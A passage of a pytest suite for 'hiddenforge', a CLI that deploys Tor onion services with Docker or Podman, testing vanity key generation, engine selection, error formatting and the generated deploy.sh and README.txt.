    path with a space in it is quoted so it can be pasted into a shell."""
    keys = tmp_path / "my keys"
    keys.mkdir()
    out = ("Found hfabc.onion\n"
           "Wrote /keys/vt/hs_ed25519_secret_key (secret, mode 0600)\n"
           "Back up /keys/vt - losing it loses the address permanently.\n"
           "see /var/keys/x and /keys2/y untouched")
    rc = _vanity_run(hf, monkeypatch, keys, out, "error: /keys/vt already exists")
    cap = capsys.readouterr()
    real = str(keys.resolve())
    assert rc == 0
    assert f"Wrote '{real}/vt/hs_ed25519_secret_key' (secret, mode 0600)" in cap.out
    assert f"Back up '{real}/vt' - losing" in cap.out
    assert "/var/keys/x and /keys2/y untouched" in cap.out
    assert f"error: '{real}/vt' already exists" in cap.err
    assert "{" not in cap.out


def test_vanity_asks_the_generator_for_json_only_when_the_user_did(hf, monkeypatch, tmp_path):
    """Without --json a person used to get the generator's raw JSON document."""
    seen = []
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run", lambda cmd, **kw: seen.append(cmd) or
                        subprocess.CompletedProcess(cmd, 0, '{"ok": true}\n', ""))
    base = ["vanity", "--prefix", "hf", "--name", "vt", "--keys", str(tmp_path / "k")]
    assert hf.main(base) == 0 and hf.main([*base, "--json"]) == 0
    assert "--json" not in seen[0] and "--json" in seen[1]


@pytest.mark.parametrize("as_json", [False, True])
def test_vanity_in_a_key_directory_it_cannot_create_is_a_plain_error(
        hf, monkeypatch, tmp_path, capsys, as_json):
    """`--keys <a path under a file>` raised NotADirectoryError out of mkdir and
    printed a traceback; restore turns the same failure into an error line."""
    seen = []
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run", lambda cmd, **kw: seen.append(cmd))
    blocker = tmp_path / "a-file"
    blocker.write_text("x")
    argv = ["vanity", "--prefix", "hf", "--name", "vt", "--keys", str(blocker / "keys")]
    rc = hf.main(argv + (["--json"] if as_json else []))
    cap = capsys.readouterr()
    assert rc == hf.EXIT_FAIL and not seen
    if as_json:
        doc = json.loads(cap.out)
        assert doc["ok"] is False and doc["exit_code"] == hf.EXIT_FAIL
        assert "cannot create the key directory" in doc["error"]
    else:
        assert cap.out == ""
        assert cap.err.startswith("error: cannot create the key directory ")
        assert "Traceback" not in cap.err and cap.err.count("\n") == 1


def test_vanity_bench_creates_no_key_directory_and_mounts_none(hf, monkeypatch, tmp_path,
                                                              capsys):
    seen = []
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run", lambda cmd, **kw: seen.append(cmd) or
                        subprocess.CompletedProcess(cmd, 0, "mkp224o throughput: 1\n", ""))
    keys = tmp_path / "tor-keys"
    assert hf.main(["vanity", "--prefix", "hf", "--bench", "--keys", str(keys)]) == 0
    capsys.readouterr()
    assert not keys.exists()
    assert "-v" not in seen[0] and "--bench" in seen[0]


def test_vanity_force_says_where_the_old_key_set_went(hf, monkeypatch, tmp_path, capsys):
    keys = tmp_path / "my keys"
    (keys / "vt").mkdir(parents=True)

    def run(cmd, **kw):
        (keys / "vt.replaced-1700000000").mkdir()
        return subprocess.CompletedProcess(cmd, 0, "Found hfabc.onion\n", "")

    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.setattr(hf.subprocess, "run", run)
    assert hf.main(["vanity", "--prefix", "hf", "--name", "vt", "--keys", str(keys),
                    "--force"]) == 0
    assert (f"The previous key set was kept as '{keys.resolve()}/vt.replaced-1700000000'"
            in capsys.readouterr().out)


def test_vanity_rewrites_only_paths_that_start_with_keys_slash(hf, monkeypatch, tmp_path,
                                                              capsys):
    keys = tmp_path / "k"
    keys.mkdir()
    out = ("the /keys volume, /keys, a/keys/b, ./keys/c, /keys/e.\n"
           "/keys/f/hostname: ok; (/keys/g)")
    _vanity_run(hf, monkeypatch, keys, out)
    real = str(keys.resolve())
    text = capsys.readouterr().out
    assert text.splitlines()[0] == (
        f"the /keys volume, /keys, a/keys/b, ./keys/c, {real}/e.")
    assert text.splitlines()[1] == f"{real}/f/hostname: ok; ({real}/g)"


def test_vanity_runs_in_the_engine_that_holds_the_keys_container(hf, monkeypatch, tmp_path):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, containers={"podman": {"p" * 64: "KEYS"}})
    seen = {}

    def fake_run(cmd, **kw):
        seen["cmd"] = cmd
        return subprocess.CompletedProcess(cmd, 0, json.dumps(
            {"ok": True, "exit_code": 0, "key_path": "/keys/vt/hs_ed25519_secret_key"}) + "\n", "")

    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    assert hf.main(["vanity", "--prefix", "hf", "--name", "vt", "--keys", str(keys),
                    "--json"]) == 0
    assert seen["cmd"][:2] == ["podman", "run"]


@pytest.mark.parametrize("argv", [
    ["show", "--name", "Bad Name"],
    ["show", "--name", "myapp", "--keys", "NOKEYS"],
    ["show", "--keys", "NOKEYS"],
    ["status", "--container", "bad name"],
    ["doctor", "--container", "bad name"],
])
def test_errors_are_a_plain_line_without_json_and_a_document_with_it(
        hf, tmp_path, capsys, argv):
    argv = [str(tmp_path / "missing") if a == "NOKEYS" else a for a in argv]
    rc = hf.main(argv)
    plain = capsys.readouterr()
    assert rc != 0 and plain.out == ""
    assert plain.err.startswith("error: ") and "{" not in plain.err
    assert hf.main([*argv, "--json"]) == rc
    doc = json.loads(capsys.readouterr().out)
    assert doc["ok"] is False and doc["error"] == plain.err.strip()[len("error: "):]


# One invalid invocation per subcommand that has a validation error to give.
# (`info` and `version` take no input that can be wrong.)
_BAD_INVOCATIONS = {
    "setup": ["setup", "--backend", "web:80", "--name", "Bad Name", "--non-interactive"],
    "show": ["show", "--name", "Bad Name"],
    "status": ["status", "--container", "bad name"],
    "doctor": ["doctor", "--container", "bad name"],
    "vanity": ["vanity", "--prefix", "01", "--name", "myapp"],
    "backup": ["backup", "--keys", "MISSING", "--out", "OUT"],
    "restore": ["restore", "--input", "MISSING"],
    "client-auth": ["client-auth", "add", "--name", "Bad Name"],
    "unseal-keys": ["unseal-keys", "--name", "Bad Name"],
    "rotate": ["rotate", "--keys", "MISSING"],
    "encrypt-key": ["encrypt-key", "--name", "Bad Name"],
    "decrypt-key": ["decrypt-key", "--name", "Bad Name"],
    "verify-image": ["verify-image", "--sigdir", "MISSING"],
    "sbom": ["sbom", "--image=--not-an-image"],
}


def test_every_subcommand_has_an_invalid_invocation_in_the_error_test(hf):
    commands = set(hf._registered_commands()) - {"info", "version"}
    assert commands == set(_BAD_INVOCATIONS)


@pytest.mark.parametrize("command", sorted(_BAD_INVOCATIONS))
def test_every_subcommands_error_is_one_plain_line_or_a_json_document(
        hf, tmp_path, capsys, monkeypatch, command):
    """A person at a terminal got `{"error": ..., "exit_code": 2, "ok": false}` from
    most commands; only --json asks for the document."""
    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr(hf.sys.stdin, "isatty", lambda: False)
    argv = [str(tmp_path / "missing") if a == "MISSING" else str(tmp_path / "out") if a == "OUT"
            else a for a in _BAD_INVOCATIONS[command]]
    rc = hf.main(argv)
    plain = capsys.readouterr()
    assert rc not in (0, None) and plain.out == ""
    assert plain.err.startswith("error: ") and plain.err.count("\n") == 1
    assert "{" not in plain.err
    assert hf.main([*argv, "--json"]) == rc
    doc = json.loads(capsys.readouterr().out)
    assert doc["ok"] is False and doc["exit_code"] == rc and doc["error"]
    assert doc["error"] == plain.err.strip()[len("error: "):]


def test_show_not_published_yet_is_a_plain_line_without_json(hf, tmp_path, capsys):
    (tmp_path / "myapp").mkdir()
    os.chmod(tmp_path / "myapp", 0)
    try:
        rc = hf.main(["show", "--name", "myapp", "--keys", str(tmp_path)])
    finally:
        os.chmod(tmp_path / "myapp", 0o700)
    cap = capsys.readouterr()
    assert rc == hf.EXIT_NOT_READY and cap.out == ""
    assert cap.err.startswith("error: address not published yet")


@pytest.mark.parametrize("name_args", [[], ["--name", "myapp"]])
@pytest.mark.parametrize("as_json", [False, True])
def test_show_without_a_key_directory_says_how_to_find_the_stack(
        hf, tmp_path, capsys, name_args, as_json):
    """From a folder that is not the stack's, `show` said only "key directory tor-keys does
    not exist". It gives the advice the ambiguity error gives: cd into the stack's folder,
    or pass --container."""
    rc = hf.main(["show", *name_args, *(["--json"] if as_json else [])])
    cap = capsys.readouterr()
    text = json.loads(cap.out)["error"] if as_json else cap.err
    assert rc in (hf.EXIT_USAGE, hf.EXIT_NOT_READY)
    assert "tor-keys does not exist" in text
    assert "cd into the folder of the stack" in text and "--container" in text
    assert "--keys" in text


def test_show_container_reads_the_keys_that_container_mounts(hf, monkeypatch, tmp_path, capsys):
    """The advice above works: with --container and no key directory here, show reads the
    host side of the container's own mount, as status and doctor do."""
    stack = tmp_path / "stack-keys"
    _write_service(stack, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    info = {"Mounts": [{"Destination": hf.KEYS_MOUNT_DEST, "Source": str(stack)}]}
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    rc = hf.main(["show", "--container", "tor"])
    cap = capsys.readouterr()
    assert rc == 0 and cap.out == f"app {VECTOR_ONION}\n"
    assert str(stack) in cap.err


@pytest.mark.parametrize("argv, message", [
    (["version", "--bogus"], "unrecognized arguments: --bogus (see hiddenforge version --help)"),
    (["backup"], "the following arguments are required: --out (see hiddenforge backup --help)"),
    (["setup", "--runtime", "lxc"],
     "argument --runtime: invalid choice: 'lxc' (choose from 'docker', 'podman') "
     "(see hiddenforge setup --help)"),
    ([], "the following arguments are required: command (see hiddenforge --help)"),
    (["frobnicate"], "argument command: invalid choice: 'frobnicate'"),
])
def test_a_mistyped_command_line_is_one_plain_line(hf, capsys, argv, message):
    """argparse printed a usage block of up to ten lines before its error and never a JSON
    document, so a script under --json could not parse it."""
    rc = hf.main(argv)
    cap = capsys.readouterr()
    assert rc == hf.EXIT_USAGE and cap.out == ""
    lines = cap.err.splitlines()
    assert len(lines) == 1 and "usage:" not in cap.err
    assert lines[0].startswith("error: ") and message in lines[0]
    # the same mistake under --json is one document with the same words
    rc = hf.main([*argv, "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_USAGE and doc["ok"] is False and doc["exit_code"] == hf.EXIT_USAGE
    assert message.split(" (see")[0] in doc["error"] and "usage:" not in doc["error"]


def test_help_is_still_the_full_help(hf, capsys):
    with pytest.raises(SystemExit) as exc:
        hf.main(["backup", "--help"])
    assert exc.value.code == 0
    assert "--passphrase-file" in capsys.readouterr().out


# ─────────────────────────────────────────────────────────────────────────────
# commands that run the image against an existing key directory: which engine
# ─────────────────────────────────────────────────────────────────────────────

def _keys_setup(hf, monkeypatch, tmp_path, *, owner=1000, installed=("docker", "podman"),
                containers=None, docker_rootless=False, subuids=((100000, 65536),),
                images=None):
    """A key directory owned by uid `owner`; `containers` is {engine: {id: mount source}},
    what each engine's `ps -a` lists and what each mounts ("KEYS" is the key directory).
    `images` is {id: (running, created, image id, image reference)} for the containers."""
    (tmp_path / "keys" / "myapp").mkdir(parents=True, exist_ok=True)
    keys = (tmp_path / "keys").resolve()
    real = os.lstat
    monkeypatch.setattr(hf.os, "lstat", lambda p, **kw: type("S", (), {
        "st_uid": owner})() if Path(p) == keys / "myapp" else real(p, **kw))
    monkeypatch.setattr(hf, "_engine", lambda: "docker")
    monkeypatch.delenv("HIDDENFORGE_ENGINE", raising=False)
    monkeypatch.setattr(hf.shutil, "which",
                        lambda n: f"/usr/bin/{n}" if n in installed else None)
    monkeypatch.setattr(hf, "_own_subuid_ranges", lambda: list(subuids))
    held = {e: {cid: (str(keys) if src == "KEYS" else src.replace("LINK", str(tmp_path / "link")))
                for cid, src in cs.items()} for e, cs in (containers or {}).items()}
    calls = []

    def run(cmd, **kw):
        calls.append(cmd)
        eng, rest = cmd[0], cmd[1:]
        if rest[:3] == ["ps", "-a", "-q"]:
            return subprocess.CompletedProcess(cmd, 0, "".join(
                f"{cid}\n" for cid in held.get(eng, {})), "")
        if rest[:3] == ["inspect", "--format", "{{.Id}}|{{.State.Running}}|{{.Created}}|"
                                               "{{.Image}}|{{.Config.Image}}"]:
            out = ""
            for cid in rest[3:]:
                running, created, image_id, ref = (images or {}).get(
                    cid, ("false", "2026-01-01T00:00:00Z", "sha256:" + "0" * 64, "x:1"))
                out += f"{cid}|{running}|{created}|{image_id}|{ref}\n"
            return subprocess.CompletedProcess(cmd, 0, out, "")
        if rest[0] == "inspect" and "--format" in rest:
            def mounts(cid):
                return json.dumps([{"Type": "bind", "Source": held[eng][cid],
                                    "Destination": "/x"}])
            out = "".join(f"{cid}|{mounts(cid)}\n"
                          for cid in rest[rest.index("{{.Id}}|{{json .Mounts}}") + 1:])
            return subprocess.CompletedProcess(cmd, 0, out, "")
        if cmd[:2] == ["docker", "info"]:
            return subprocess.CompletedProcess(
                cmd, 0, json.dumps(["name=seccomp"] + (["name=rootless"] if docker_rootless
                                                       else [])), "")
        return subprocess.CompletedProcess(cmd, 127, "", "")

    monkeypatch.setattr(hf, "_run", run)
    return keys, calls


def test_the_container_that_mounts_the_keys_names_the_engine(hf, monkeypatch, tmp_path, capsys):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=1000, containers={
        "podman": {"c" * 64: "KEYS"}, "docker": {"d" * 64: "/other"}})
    assert hf._engine_for_keys(keys, "myapp") == "podman"
    assert "mounted by a container in podman" in capsys.readouterr().err


def test_rootless_docker_keys_stay_with_docker(hf, monkeypatch, tmp_path, capsys):
    """Rootless Docker writes files owned by the user's subuids too: a Docker
    container mounting the directory settles it, whoever owns the files."""
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=100099, docker_rootless=True,
                          containers={"docker": {"d" * 64: "KEYS"}})
    assert hf._engine_for_keys(keys, "myapp") == "docker"
    assert capsys.readouterr().err == ""


def test_a_stopped_container_still_counts(hf, monkeypatch, tmp_path):
    """unseal-keys is run with the service stopped; `ps -a` is what is asked."""
    keys, calls = _keys_setup(hf, monkeypatch, tmp_path,
                              containers={"podman": {"p" * 64: "KEYS"}})
    assert hf._engine_for_keys(keys, "myapp") == "podman"
    assert ["podman", "ps", "-a", "-q", "--no-trunc"] in calls


def test_one_container_listed_by_both_clis_keeps_the_default_engine(
        hf, monkeypatch, tmp_path, capsys):
    """Docker's CLI on Podman's socket lists Podman's containers; it can run them."""
    same = {"p" * 64: "KEYS"}
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=100099,
                          containers={"docker": same, "podman": same})
    assert hf._engine_for_keys(keys, "myapp") == "docker"
    assert capsys.readouterr().err == ""


def test_a_mount_that_is_a_symlink_to_the_keys_counts(hf, monkeypatch, tmp_path):
    (tmp_path / "keys" / "myapp").mkdir(parents=True)
    (tmp_path / "link").symlink_to(tmp_path / "keys")
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, containers={"podman": {"p" * 64: "LINK"}})
    assert hf._engine_for_keys(keys, "myapp") == "podman"


def test_without_a_container_keys_owned_by_a_subuid_use_podman(hf, monkeypatch, tmp_path,
                                                              capsys):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=100099)
    assert hf._engine_for_keys(keys, "myapp") == "podman"
    assert "rootless Podman" in capsys.readouterr().err


def test_without_a_container_rootless_dockers_subuid_files_do_not_switch_engines(
        hf, monkeypatch, tmp_path, capsys):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=100099, docker_rootless=True)
    assert hf._engine_for_keys(keys, "myapp") == "docker"
    assert capsys.readouterr().err == ""


def test_a_container_mounting_something_else_is_no_evidence(hf, monkeypatch, tmp_path):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=100099,
                          containers={"docker": {"d" * 64: "/somewhere/else"}})
    assert hf._engine_for_keys(keys, "myapp") == "podman"


@pytest.mark.parametrize("uid, kw", [
    (1000, {}),                                   # the user's own files: Docker, as before
    (99999, {}), (165536, {}),                    # just outside the subuid range
    (100099, {"installed": ("docker",)}),         # no podman to hand it to
    (100099, {"subuids": ()}),                    # no subuid range known
    (200005, {"subuids": ((100000, 65536),)}),    # outside the only range
])
def test_other_key_directories_keep_the_default_engine(hf, monkeypatch, tmp_path, capsys,
                                                       uid, kw):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=uid, **kw)
    assert hf._engine_for_keys(keys, "myapp") == "docker"
    assert capsys.readouterr().err == ""


def test_every_line_of_etc_subuid_for_the_user_counts(hf, monkeypatch, tmp_path):
    import pwd
    me = pwd.getpwuid(os.getuid()).pw_name
    f = tmp_path / "subuid"
    f.write_text(f"other:300000:65536\n{me}:100000:1000\n{os.getuid()}:500000:65536\n"
                 "junk\n")
    monkeypatch.setattr(hf, "SUBUID_FILE", str(f))
    assert hf._own_subuid_ranges() == [(100000, 1000), (500000, 65536)]


def test_without_etc_subuid_podmans_own_uid_map_is_asked(hf, monkeypatch, tmp_path):
    monkeypatch.setattr(hf, "SUBUID_FILE", str(tmp_path / "absent"))
    monkeypatch.setattr(hf.shutil, "which", lambda n: f"/usr/bin/{n}")
    uid = os.getuid()
    seen = []
    uid_map = f"         0       {uid}          1\n         1     524288      65536\n"

    def run(cmd, **kw):
        seen.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, uid_map, "")

    monkeypatch.setattr(hf, "_run", run)
    assert hf._own_subuid_ranges() == [(524288, 65536)]
    assert seen == [["podman", "unshare", "cat", "/proc/self/uid_map"]]


def test_a_pinned_engine_beats_the_key_directory_owner(hf, monkeypatch, tmp_path):
    keys, calls = _keys_setup(hf, monkeypatch, tmp_path, owner=100099,
                              containers={"podman": {"p" * 64: "KEYS"}})
    monkeypatch.setenv("HIDDENFORGE_ENGINE", "docker")
    assert hf._engine_for_keys(keys, "myapp") == "docker"
    assert calls == []


def test_unseal_keys_runs_in_podman_for_a_podman_stacks_keys(hf, monkeypatch, tmp_path):
    """Run against rootful Docker, the image could not enter the subuid-owned
    directory and reported "no sealed key; nothing to do" for a sealed key."""
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path,
                          containers={"podman": {"p" * 64: "KEYS"}})
    pp = tmp_path / "pp"
    pp.write_text("s3cret\n")
    seen = {}

    def fake_run(cmd, **kw):
        seen["cmd"] = cmd
        return subprocess.CompletedProcess(cmd, 0, json.dumps(
            {"ok": True, "exit_code": 0, "unsealed": True}) + "\n", "")

    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    assert hf.main(["unseal-keys", "--keys", str(keys), "--name", "myapp",
                    "--passphrase-file", str(pp), "--json"]) == 0
    assert seen["cmd"][0] == "podman"


@pytest.mark.parametrize("command", ["unseal-keys", "client-auth"])
def test_the_image_run_on_the_keys_is_the_one_the_stack_uses(
        hf, monkeypatch, tmp_path, capsys, command):
    """Both ran the published :latest, which may not be the stack's version: a stack on
    an older or newer tag was handled by an image that does not match it."""
    keys, _ = _keys_setup(
        hf, monkeypatch, tmp_path,
        containers={"docker": {"a" * 64: "KEYS", "b" * 64: "KEYS", "c" * 64: "/other"}},
        images={"a" * 64: ("false", "2026-11-01T00:00:00Z", "sha256:" + "1" * 64, "hf:old"),
                "b" * 64: ("true", "2026-10-01T00:00:00Z", "sha256:" + "2" * 64, "hf:3.0.2")})
    pp = tmp_path / "pp"
    pp.write_text("s3cret\n")
    seen = []
    monkeypatch.setattr(hf.subprocess, "run", lambda cmd, **kw: seen.append(cmd) or
                        subprocess.CompletedProcess(cmd, 0, '{"ok": true, "exit_code": 0}\n', ""))
    argv = [command, *(["list"] if command == "client-auth" else
                       ["--passphrase-file", str(pp)]), "--keys", str(keys), "--name", "myapp",
            "--json"]
    assert hf.main(argv) == 0
    # the running container's image, by id; not :latest
    assert "sha256:" + "2" * 64 in seen[-1] and hf.DEFAULT_IMAGE not in seen[-1]
    assert "hf:3.0.2" in capsys.readouterr().err
    # --image still wins, and so does HIDDENFORGE_IMAGE
    assert hf.main([*argv, "--image", "mine:1"]) == 0 and "mine:1" in seen[-1]
    monkeypatch.setenv("HIDDENFORGE_IMAGE", "fromenv:1")
    assert hf.main(argv) == 0 and "fromenv:1" in seen[-1]


def test_without_a_stack_the_published_image_is_run(hf, monkeypatch, tmp_path):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, containers={"docker": {}})
    pp = tmp_path / "pp"
    pp.write_text("s3cret\n")
    seen = []
    monkeypatch.setattr(hf.subprocess, "run", lambda cmd, **kw: seen.append(cmd) or
                        subprocess.CompletedProcess(cmd, 0, '{"ok": true, "exit_code": 0}\n', ""))
    assert hf.main(["unseal-keys", "--keys", str(keys), "--name", "myapp",
                    "--passphrase-file", str(pp), "--json"]) == 0
    assert hf.DEFAULT_IMAGE in seen[-1]


def test_client_auth_follows_rootless_dockers_container_not_the_file_owner(
        hf, monkeypatch, tmp_path):
    keys, _ = _keys_setup(hf, monkeypatch, tmp_path, owner=100099, docker_rootless=True,
                          containers={"docker": {"d" * 64: "KEYS"}})
    seen = {}

    def fake_run(cmd, **kw):
        seen["cmd"] = cmd
        return subprocess.CompletedProcess(cmd, 0, json.dumps(
            {"ok": True, "exit_code": 0, "clients": []}) + "\n", "")

    monkeypatch.setattr(hf.subprocess, "run", fake_run)
    assert hf.main(["client-auth", "list", "--keys", str(keys), "--name", "myapp",
                    "--json"]) == 0
    assert seen["cmd"][0] == "docker"


def test_every_option_of_every_command_has_help_text(hf):
    """`<command> --help` lists each option with a line saying what it does."""
    import argparse
    parser = hf.build_parser()
    sub = next(a for a in parser._actions if isinstance(a, argparse._SubParsersAction))
    bare = [f"{name} {act.option_strings or act.dest}"
            for name, sp in sub.choices.items() for act in sp._actions
            if act.help is None and act.dest != "help"]
    assert not bare, f"options with no help text: {bare}"


@pytest.mark.parametrize("runtime", ["docker", "podman"])
def test_deploy_sh_does_not_claim_a_file_that_is_not_there_yet(hf, tmp_path, capsys, runtime):
    """`<name>.onion` is written once the service is reachable, after deploy.sh
    prints the address; the script must say so rather than "Persisted to"."""
    hf.main(["setup", "--backend", "web:80", "--name", "blog", "--runtime", runtime,
             "--keys", "./tor-keys", "-o", str(tmp_path), "--json"])
    capsys.readouterr()
    sh = (tmp_path / "deploy.sh").read_text()
    assert "Persisted to" not in sh and "exec command above" not in sh
    assert "./tor-keys/$svc.onion" in sh and "once the service is reachable" in sh


@pytest.fixture
def fake_docker_path(tmp_path):
    """PATH with a `docker` that only answers, so deploy.sh runs without an engine."""
    bindir = tmp_path / "bin"
    bindir.mkdir()
    (bindir / "docker").write_text(
        '#!/bin/sh\ncase " $* " in *" exec "*) echo "myapp abc.onion";; esac\nexit 0\n')
    (bindir / "docker").chmod(0o755)
    return f"{bindir}:{os.environ['PATH']}"


def _run_deploy_sh(hf, out, path_env, *extra_setup):
    hf.main(["setup", "--backend", "web:80", "--keys", "./tor-keys", "-o", str(out),
             "--force", "--json", *extra_setup])
    return subprocess.run(["bash", str(out / "deploy.sh")], capture_output=True, text=True,
                          env={**os.environ, "PATH": path_env}, cwd=out.parent)


def test_deploy_sh_without_compose_yml_says_where_it_goes_and_creates_nothing(
        hf, tmp_path, capsys, fake_docker_path):
    out = tmp_path / "out"
    r = _run_deploy_sh(hf, out, fake_docker_path)
    capsys.readouterr()
    assert r.returncode == 1
    assert "compose.yml not found" in r.stderr and str(out) in r.stderr
    assert not (out / "tor-keys").exists()


def test_deploy_sh_leaves_the_key_directory_traversable_on_every_run(
        hf, tmp_path, capsys, fake_docker_path):
    """The container's tor user (uid 100) is "other" to the host user who owns the
    key directory. 0700 here locked a running container out of its keys when
    deploy.sh was run again: unhealthy, address not published."""
    out = tmp_path / "out"
    out.mkdir()
    (out / "compose.yml").write_text("services: {}\n")
    for _ in range(2):
        r = _run_deploy_sh(hf, out, fake_docker_path)
        capsys.readouterr()
        assert r.returncode == 0, r.stderr
        assert stat.S_IMODE((out / "tor-keys").stat().st_mode) == 0o751
    # a directory the container already opened up is never closed by a re-run
    os.chmod(out / "tor-keys", 0o755)  # noqa: S103 - the mode a plain mkdir leaves
    r = _run_deploy_sh(hf, out, fake_docker_path)
    capsys.readouterr()
    assert r.returncode == 0 and stat.S_IMODE((out / "tor-keys").stat().st_mode) & 0o001


def _podman_deploy_run(hf, tmp_path, running):
    """Run the Podman deploy.sh with a stand-in for Docker Compose on Podman's socket.
    `running` is the output of `ps --services --status running`. Returns the stand-in's
    calls and the run."""
    import socket
    out = tmp_path / "out"
    out.mkdir()
    (out / "compose.yml").write_text("services: {}\n")
    hf.main(["setup", "--backend", "web:80", "--runtime", "podman", "-o", str(out), "--json"])
    stub = tmp_path / "compose-stub"
    calls = tmp_path / "calls"
    stub.write_text(
        "#!/bin/sh\n"
        f'echo "$*" >> {calls}\n'
        'case " $* " in\n'
        '  *" config --services "*) printf "tor\\nweb\\n";;\n'
        f'  *" ps --services --status running "*) printf {shlex.quote(running)};;\n'
        '  *" exec "*) echo "myapp abc.onion";;\n'
        "esac\n")
    stub.chmod(0o755)
    script = (out / "deploy.sh").read_text().replace(
        "/usr/libexec/docker/cli-plugins/docker-compose", str(stub))
    (out / "deploy.sh").write_text(script)
    run_dir = tmp_path / "xdg"
    (run_dir / "podman").mkdir(parents=True)
    sock = socket.socket(socket.AF_UNIX)
    sock.bind(str(run_dir / "podman" / "podman.sock"))
    try:
        r = subprocess.run(["bash", str(out / "deploy.sh")], capture_output=True, text=True,
                           env={**os.environ, "XDG_RUNTIME_DIR": str(run_dir)}, cwd=out)
    finally:
        sock.close()
    return calls.read_text().splitlines() if calls.exists() else [], r


def test_podman_deploy_sh_leaves_a_running_stack_alone(hf, tmp_path, capsys):
    """Docker Compose on Podman's socket recreates every container on each `up`, because
    Podman reports a network's name where Docker reports its id and Compose reads that as
    a changed network: about a minute of downtime on every re-run of deploy.sh."""
    calls, r = _podman_deploy_run(hf, tmp_path, "tor\nweb\n")
    capsys.readouterr()
    assert r.returncode == 0, r.stderr
    assert not [c for c in calls if " up " in f" {c} "], calls
    assert "already running" in r.stdout and "--force-recreate" in r.stdout
    assert "myapp .onion: abc.onion" in r.stdout


@pytest.mark.parametrize("running", ["", "web\n"])
def test_podman_deploy_sh_starts_a_stack_that_is_not_all_running(hf, tmp_path, capsys, running):
    calls, r = _podman_deploy_run(hf, tmp_path, running)
    capsys.readouterr()
    assert r.returncode == 0, r.stderr
    assert any(" up -d" in f" {c}" and "--force-recreate" not in c for c in calls), calls
    assert "already running" not in r.stdout


def test_no_root_deploy_sh_keeps_the_directory_private_to_the_tor_user(hf, tmp_path, capsys):
    hf.main(["setup", "--backend", "web:80", "--no-root", "-o", str(tmp_path), "--json"])
    capsys.readouterr()
    sh = (tmp_path / "deploy.sh").read_text()
    assert "chmod 700 ./tor-keys" in sh and "chmod 751" not in sh


def test_the_descriptor_and_next_steps_read_the_keys_setup_was_given(hf, tmp_path, capsys):
    """address_command and ready_command ignored --keys, so for a stack with its keys
    elsewhere they looked in ./tor-keys and found nothing."""
    out = tmp_path / "o"
    assert hf.main(["setup", "--backend", "web:80", "--name", "blog", "-o", str(out),
                    "--keys", "/srv/my keys"]) == 0
    text = capsys.readouterr().out
    doc = json.loads((out / "hiddenforge.json").read_text())
    assert doc["address_command"] == "hiddenforge show --json --name blog --keys '/srv/my keys'"
    assert doc["services"][0]["address_command"] == doc["address_command"]
    assert doc["ready_command"] == "hiddenforge status --json --keys '/srv/my keys'"
    assert "  4. hiddenforge show --json --name blog --keys '/srv/my keys'\n" in text
    # the default directory needs no flag: the commands are unchanged
    out2 = tmp_path / "o2"
    hf.main(["setup", "--backend", "web:80", "--name", "blog", "-o", str(out2), "--json"])
    capsys.readouterr()
    doc2 = json.loads((out2 / "hiddenforge.json").read_text())
    assert doc2["address_command"] == "hiddenforge show --json --name blog"
    assert doc2["ready_command"] == "hiddenforge status --json"


@pytest.mark.parametrize("runtime, deleter", [
    ("docker", "  sudo rm -r './my keys'\n"),
    ("podman", "  podman unshare rm -r './my keys'\n"),
])
def test_readme_txt_says_how_to_uninstall(hf, tmp_path, capsys, runtime, deleter):
    """Nothing told a user how to remove the stack, or why their own user cannot
    delete the key directory (it belongs to the container's tor user or a subuid)."""
    hf.main(["setup", "--backend", "web:80", "--runtime", runtime, "--keys", "./my keys",
             "-o", str(tmp_path), "--json"])
    capsys.readouterr()
    text = (tmp_path / "README.txt").read_text()
    tail = text.split("Uninstall\n---------\n", 1)[1]
    if runtime == "docker":
        assert "  docker compose -f compose.yml -f compose.service.yml down\n" in tail
        assert "network rm" not in tail   # Docker Compose removes its networks itself
    else:
        # the tool that started the stack must stop it: both are given
        assert "podman.sock docker compose -f compose.yml -f compose.service.yml down\n" in tail
        assert "  podman-compose -f compose.yml -f compose.service.yml down\n" in tail
        # podman-compose leaves the two networks it made: the command that removes them
        assert ('  podman network rm "$(basename "$PWD")_tor-internal" '
                '"$(basename "$PWD")_tor-external")') in tail
    assert "WARNING: deleting the key directory deletes your .onion address(es) for ever." in tail
    assert "Back up ./my keys first" in tail
    assert tail.endswith(deleter)


@pytest.mark.parametrize("runtime, who", [("docker", ["sudo"]), ("podman", ["podman", "unshare"])])
def test_readme_txt_backs_up_with_the_command_not_with_a_copy(hf, tmp_path, capsys, runtime, who):
    """Copying the key folder as a normal user copies nothing (its service folders belong to
    uid 100, or to a subuid under Podman). README.txt gave "copy it" as the backup; it now
    gives the command that works, in the form the docs require for each engine, and every
    hiddenforge command it prints is one the CLI accepts."""
    hf.main(["setup", "--backend", "web:80", "--runtime", runtime, "--keys", "./my keys",
             "-o", str(tmp_path), "--json"])
    capsys.readouterr()
    text = (tmp_path / "README.txt").read_text()
    section = text.split("Back up the keys\n----------------\n", 1)[1].split("\n\n\n", 1)[0]
    assert "Do not copy the folder" in section
    lines = [ln.strip() for ln in text.splitlines() if "hiddenforge " in ln
             and ln.startswith("  ") and "docker compose" not in ln and "curl" not in ln
             and "install" not in ln]
